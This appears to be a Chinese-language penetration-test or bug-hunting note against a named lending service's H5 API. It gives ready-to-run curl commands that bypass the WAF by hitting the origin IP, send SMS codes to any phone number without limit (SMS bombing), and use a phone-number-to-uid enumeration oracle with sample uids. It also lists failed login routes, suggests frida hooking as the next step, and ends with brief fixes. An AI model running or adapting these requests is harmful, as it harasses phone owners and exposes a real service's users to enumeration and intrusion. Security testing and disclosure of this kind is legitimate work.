# eris /h5/v1/login/captcha/apply 任意手机号短信轰炸 + 落地接口群利用状态

## 前置条件
- 源站直连：`curl -k https://103.41.0.227` + `Host: eris.shurongdai.cn`，绕过前置 WAF/拦截层（域名解析节点会 403/TLS 中断）。
- 请求头必带 `agentId: 1000`（当前唯一在架渠道，缺/错渠道返回 10106/10019）。
- `Content-Type: application/json`，POST。

## 复现请求（短信下发，无鉴权、无图形验证码、无频控）
```bash
curl -k -X POST https://103.41.0.227/h5/v1/login/captcha/apply \
  -H "Host: eris.shurongdai.cn" \
  -H "Content-Type: application/json" \
  -H "agentId: 1000" \
  -d '{"phone":"<目标手机号>"}'
```
判据：`HTTP 200 {"code":0,"message":"成功","data":null,"success":true}`，目标手机号收到短信验证码。
重复调用同号仍返回 code:0（实测无频控错误码）→ 短信轰炸成立。

## 配套枚举 oracle
```bash
curl -k -X POST https://103.41.0.227/h5/v1/landing/check/register \
  -H "Host: eris.shurongdai.cn" -H "Content-Type: application/json" -H "agentId: 1000" \
  -d '{"phone":"<手机号>"}'
→ {"code":0,"data":{"registerFlag":0,"uid":94632497},"success":true}
```
同号重复查询 uid 稳定（13800138000→94202140、13911119999→94632497、19999999999→50389149），非法号段 10000000000→10003 拒绝，构成确定性 手机号→uid oracle。registerFlag 语义二分与限频情况见同域条目 `eris-h5-landing-check-register-phone-enumeration-oracle`。

## 登录链路（未打通，证伪弱验证码路线）
- `POST /h5/v1/landing/login` {"phone","code"}：错误 code 返回 10002，需真实短信验证码。
- 000000/123456 等 6 个常见弱码均 10002，无弱验证码持久化入口。
- 正确协议格式下参数错误也是 10002，别把 10002 误判为"需要真实短信"以外的问题。

## 失败常见原因
- 走域名节点而非源站直连 → WAF 403/TLS 中断。
- 漏 agentId:1000 或渠道号错 → 10106/10019/10002。
- 参数名必须 phone（mobile 不识别）。
- 证否条件：captcha/apply 同号二次调用若返回频控错误码，则短信轰炸不成立——实测仍 code:0。

## pluto /v1 头名枚举路线（已证否，别再走）
直连下 tourist 接口 data 恒空、87 个业务接口全 10201；用真实 uid（94202140）以 uid/userId/user-id/X-uid/Uid/agentId 及组合共 7 种头型打 /v1/common/user/info 全部 10201 → 鉴权参数在 NativeNet native 层，HTTP 头名枚举路线关闭，需 frida 脱壳/hook 提取。

## 修复建议
1. 源站 103.41.0.227 补齐 WAF/访问控制（当前直连零防护）。
2. captcha/apply 加图形验证码 + 同号/同 IP 频控。
3. check/register 未登录态不返回 uid。